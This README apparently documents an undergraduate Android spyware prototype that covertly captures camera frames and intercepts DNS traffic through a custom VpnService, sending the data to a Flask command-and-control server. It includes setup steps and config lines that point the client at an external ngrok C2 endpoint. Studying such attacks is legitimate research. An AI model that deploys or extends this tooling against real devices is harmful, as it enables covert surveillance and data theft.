# 🛡️ Cross-Layer Security: DNS Exfiltration & Visual Surveillance

**Author:** Md. Iftekhar Islam Tamim  
---

## 📝 Project Overview

This project is a **security research prototype** that demonstrates vulnerabilities across multiple system layers by combining **mobile hardware access**, **OS-level VPN manipulation**, and **network-based data exfiltration**.

A custom Android `VpnService` is used to intercept traffic and covertly exfiltrate sensitive data to a remote **Command & Control (C2)** server. The goal is not exploitation for profit, but **understanding how real-world attacks bypass layered defenses**.

Real-world analogy:  
This mirrors how spyware on compromised phones routes traffic through a fake “secure tunnel” while silently leaking data in the background, similar to how some nation-state malware operates.

---

## 🧠 Key Research Areas

### 🔩 Hardware Layer
- Stealth capture of camera frames
- Frame-level manipulation before transmission

### 🧩 OS Layer
- Custom Android `VpnService`
- Bypasses normal app sandbox restrictions
- Demonstrates how system-level services override app permissions

### 🌐 Network Layer
- DNS request interception
- Traffic pattern analysis
- Covert data signaling via DNS logs

### 🎯 C2 Layer
- Python-based Flask server
- Reconstructs exfiltrated data
- Monitors attack lifecycle in real time

---

## 🏗️ Repository Structure

This project follows a **Monorepo** approach so both attacker and listener evolve together.

```text
.
├── mobile_app/                     # Flutter & Kotlin client
│   └── android/app/src/main/kotlin/.../myvpn.kt
├── Server/                         # Python Flask C2 server
│   ├── server.py                   # Core attack & logging logic
│   └── requirements.txt            # Flask, OpenCV, NumPy
├── .gitignore                      # Excludes sensitive data
└── README.md                       # Documentation
# ⚙️ Configuration & Customization

To bind the Android client with your own C2 infrastructure (e.g. ngrok), update the following files.

## 1️⃣ Android Native Layer (myvpn.kt)

Handles raw packet interception and DNS logging.

**Path:**
```
mobile_app/android/app/src/main/kotlin/.../myvpn.kt
```

**Update:**
```kotlin
val dnsEndpoint = "https://your-ngrok-url.ngrok-free.dev/dns_log"
```

**Important Note:**

The `VpnService.Builder` explicitly excludes the app's own traffic from tunneling. Without this safeguard, the VPN would intercept its own packets and create an infinite loop. This is a real pitfall that has crashed poorly written malware in the wild.

## 2️⃣ Flutter Network Layer (network_service.dart)

Handles image and frame exfiltration from the UI layer.

**Path:**
```
mobile_app/lib/services/network_service.dart
```

**Update:**
```dart
static const String baseUrl = "https://your-ngrok-url.ngrok-free.dev";
```

---

# 🚀 Deployment Guide

## 🖥️ Attacker Server (C2)

Navigate to the server directory:
```bash
cd Server
```

Create and activate a virtual environment:
```bash
python3 -m venv venv
source venv/bin/activate
```

Install dependencies:
```bash
pip install -r requirements.txt
```

Start the C2 listener:
```bash
python3 server.py
```

## 📱 Mobile Client

Navigate to the Flutter project:
```bash
cd mobile_app
```

Install dependencies:
```bash
flutter pub get
```

Run on a connected Android device:
```bash
flutter run
```

**Note:** ADB must be enabled. A physical device is strongly recommended over an emulator for realistic results.

---

# 🧪 Security Analysis (MITM Perspective)

The system is optimized for Burp Suite–based inspection.

Researchers can:
- Intercept raw binary camera frames
- Inspect DNS exfiltration patterns
- Modify server responses (e.g. replace `200 OK` with `HACKED_BY_TAMIM`)
- Observe device-side behavior under tampered network conditions

This simulates how attackers test malware resilience against network interference.

---

# 🛡️ Ethical & Security Disclaimer

**This project is strictly for academic and defensive security research.**

- Developed as part of an undergraduate CSE curriculum
- Intended to study how layered defenses fail
- Unauthorized deployment or misuse is prohibited

**Understanding attacks is the first step toward stopping them.**

---

# 📂 Data Protection (.gitignore)

Sensitive artifacts are intentionally excluded:

```gitignore
/Server/venv/
/Server/captured_data/     # Exfiltrated frames & logs
__pycache__/
```

This prevents accidental leakage of real captured data into version control.
